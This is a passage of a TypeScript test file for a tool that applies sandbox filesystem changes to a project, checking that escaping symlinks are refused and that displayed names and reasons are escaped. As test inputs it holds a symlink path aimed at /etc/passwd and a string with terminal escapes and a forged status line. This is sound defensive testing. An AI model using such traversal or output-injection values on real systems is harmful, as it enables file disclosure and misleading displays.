        Object.entries(links).map(([name, target]) => ({
          op: 'symlink' as const,
          path: [Buffer.from(name)],
          target: Buffer.from(target),
        })),
        root,
        project,
      ).map((change) => [change.path.toString(), change.op === 'refuse' ? change.reason : 'kept']);
    } finally {
      close(root);
    }
  };

  test('refuses a link that goes on past a part that is absent or not a directory', () => {
    const project = runtimeDir();
    mkdirSync(join(project, 'sub'));
    writeFileSync(join(project, 'file.txt'), 'x');
    expect(
      check(project, {
        // A later application of `missing -> /usr/` would make it lead to /etc/passwd.
        through: 'missing/../etc/passwd',
        file: 'file.txt/../sub',
        last: 'sub/not-yet',
        plain: 'file.txt',
      }),
    ).toEqual([
      ['through', LINK_LEAVES],
      ['file', LINK_LEAVES],
      ['last', 'kept'],
      ['plain', 'kept'],
    ]);
  });

  test('makes a link after the links it leads through, and not at all when one of them fails', () => {
    for (const fail of [false, true]) {
      const runtime = runtimeDir();
      const project = join(runtime, 'project');
      const upper = join(runtime, 'upper');
      mkdirSync(join(project, 'locked'), { recursive: true });
      writeFileSync(join(project, 'safe.txt'), 'safe');
      symlinkSync('/etc', join(project, 'locked', 'z'));
      // The sandbox points locked/z at a file of the project, and adds a link through it.
      mkdirSync(join(upper, 'locked'), { recursive: true });
      chmodSync(join(upper, 'locked'), statSync(join(project, 'locked')).mode & 0o7777);
      symlinkSync('../safe.txt', join(upper, 'locked', 'z'));
      symlinkSync('locked/z', join(upper, 'a'));
      const root = openDirectory(project);
      try {
        // Whether `a` was there when locked/z was about to be replaced.
        const seen: { a: boolean | null } = { a: null };
        const outcome = applyChanges(classify(readUpper(upper), root), {
          projectRoot: root,
          projectPath: project,
          upperPath: upper,
          since: BigInt(Date.now() + 1_000) * 1_000_000n,
          step: (step, change) => {
            const path = change.path.map(String).join('/');
            if (fail && path === 'locked/z') throw new Error('the host holds locked/z');
            if (step === 'moving' && path === 'locked/z') {
              seen.a = lstatSync(join(project, 'a'), { throwIfNoEntry: false }) !== undefined;
            }
          },
        });
        if (fail) {
          expect(lstatSync(join(project, 'a'), { throwIfNoEntry: false })).toBeUndefined();
          expect(readlinkSync(join(project, 'locked', 'z'))).toBe('/etc');
          expect(outcome.stopped?.change.path.map(String).join('/')).toBe('locked/z');
          expect(outcome.notReached.map((change) => change.path.map(String).join('/'))).toContain(
            'a',
          );
        } else {
          expect(seen.a).toBe(false);
          expect(realpathSync(join(project, 'a'))).toBe(join(project, 'safe.txt'));
        }
      } finally {
        close(root);
      }
    }
  });

  test('stops resolving links once they took too many steps', () => {
    const project = runtimeDir();
    mkdirSync(join(project, 'sub'));
    // Each target, as long as a link's can be, looks `sub` up again and again.
    const target = `${'sub/../'.repeat(580)}sub`;
    const verdicts = check(
      project,
      Object.fromEntries(Array.from({ length: 2_000 }, (_, i) => [`link-${i}`, target])),
    );
    expect(verdicts[0]).toEqual(['link-0', 'kept']);
    expect(verdicts.at(-1)).toEqual(['link-1999', LINK_TOO_COSTLY]);
  }, 60_000);

  test.skipIf(systemLinkOut === undefined)(
    'refuses a link to /usr that resolves out of it on the host',
    () => {
      const project = runtimeDir();
      expect(check(project, { out: systemLinkOut as string, env: '/usr/bin/env' })).toEqual([
        ['out', LINK_LEAVES],
        ['env', 'kept'],
      ]);
    },
  );
});

describe('the summary of the changes', () => {
  test('escapes control and bidirectional characters, backslashes and bytes that are not UTF-8', () => {
    const path = [
      Buffer.from('dir'),
      Buffer.from('a\nb‮c\\d\x1b[31m'),
      Buffer.from([0x66, 0xff, 0x0a]),
    ];
    expect(displayPath(path)).toBe('dir/a\\nb\\u{202e}c\\\\d\\x1b[31m/f\\xff\\x0a');
  });

  test('shows a byte order mark and other invisible characters, so two names never look the same', () => {
    expect(displayPath([Buffer.from('\ufeffpackage.json')])).toBe('\\u{feff}package.json');
    expect(displayPath([Buffer.from('package\u200b.json')])).toBe('package\\u{200b}.json');
    // Tag characters, a variation selector, a filler, a grapheme joiner and a line separator.
    expect(displayPath([Buffer.from('a\u{e0041}b\ufe0fc\u3164d\u034fe\u2028f')])).toBe(
      'a\\u{e0041}b\\u{fe0f}c\\u{3164}d\\u{34f}e\\u{2028}f',
    );
    expect(displayPath([Buffer.from('package.json')])).toBe('package.json');
    // A C1 control of UTF-8 and a byte that is not UTF-8.
    expect(displayPath([Buffer.from('a\u0080')])).toBe('a\\u{80}');
    expect(displayPath([Buffer.from([0x61, 0x80])])).toBe('a\\x80');
  });

  test('lists each entry with what changes, and marks what runs without being invoked', () => {
    const plain = {
      added: (s: string) => s,
      removed: (s: string) => s,
      attention: (s: string) => s,
      dim: (s: string) => s,
    };
    const text = formatChanges(
      [
        { path: 'src/app.ts', change: 'modified', kind: 'file', lines: { added: 2, removed: 1 } },
        { path: 'lib', change: 'added', kind: 'directory', entries: 3, bytes: 1500 },
        { path: 'link', change: 'replaced', kind: 'link', replaces: 'file', target: 'app.txt' },
        { path: 'tool.sh', change: 'mode', kind: 'file', mode: '644 → 755' },
        {
          path: '.envrc',
          change: 'added',
          kind: 'file',
          lines: { added: 1, removed: 0 },
          attention: 'runs when a shell enters its directory',
        },
        { path: '.git', change: 'refused', kind: 'other', reason: GIT_NEVER_CHANGED },
      ],
      plain,
    );
    expect(text).toBe(
      [
        'Changes in the sandbox:',
        '  modified src/app.ts  +2 -1',
        '  added    lib/  3 entries, 1.5KB',
        '  replaced link → app.txt  replaces a file',
        '  mode     tool.sh  644 → 755',
        '  added    .envrc  +1  ! runs when a shell enters its directory',
        '  refused  .git  .git is never changed',
        '',
      ].join('\n'),
    );
    expect(formatChanges([], plain)).toBe('The sandbox made no changes to the project.\n');
  });

  test('escapes a reason, which can quote a name the sandbox chose', () => {
    const plain = {
      added: (s: string) => s,
      removed: (s: string) => s,
      attention: (s: string) => s,
      dim: (s: string) => s,
    };
    const reason = "EACCES: symlink 'x\nApplied the changes to the project.\x1b[2J'";
    const text = formatApplyReport(
      {
        applied: [],
        notApplied: [{ path: 'link', status: 'conflict', reason }],
        stopped: { path: 'link', reason },
      },
      plain,
    );
    expect(text).not.toContain('\x1b');
    expect(text.split('\n').filter((line) => line.startsWith('Applied the changes'))).toEqual([]);
    expect(text).toContain("x\\nApplied the changes to the project.\\x1b[2J'");
  });
});

describe('the exit code of an application', () => {
  const change = { op: 'refuse', path: [Buffer.from('x')], reason: 'r' } satisfies Change;
  const outcome = (part: Partial<ApplyOutcome>): ApplyOutcome => ({
    applied: [],
    conflicts: [],
    refused: [],
    stopped: null,
    notReached: [],
    ...part,
  });

  const git = (...path: string[]): Change => ({
    op: 'refuse',
    path: path.map((part) => Buffer.from(part)),
    reason: GIT_NEVER_CHANGED,
  });

  test('is 0 when everything was applied, the refusal of the project own .git aside', () => {
    expect(appliedExitCode(outcome({}))).toBe(0);
    expect(appliedExitCode(outcome({ refused: [{ change: git('.git'), reason: 'r' }] }))).toBe(0);
  });

  test('is 4 for the refusal of a .git deeper in the project, a repository the task made', () => {
    const nested = git('deps', 'x', '.git');
    expect(appliedExitCode(outcome({ refused: [{ change: nested, reason: 'r' }] }))).toBe(4);
  });

  test('is 4 when a change was not applied, and 5 when the application stopped', () => {
    expect(appliedExitCode(outcome({ conflicts: [{ change, reason: 'changed' }] }))).toBe(4);
    expect(
      appliedExitCode(outcome({ refused: [{ change, reason: 'a FIFO is not applied' }] })),
    ).toBe(4);
    expect(appliedExitCode(outcome({ stopped: { change, reason: 'EACCES' } }))).toBe(5);
  });
});
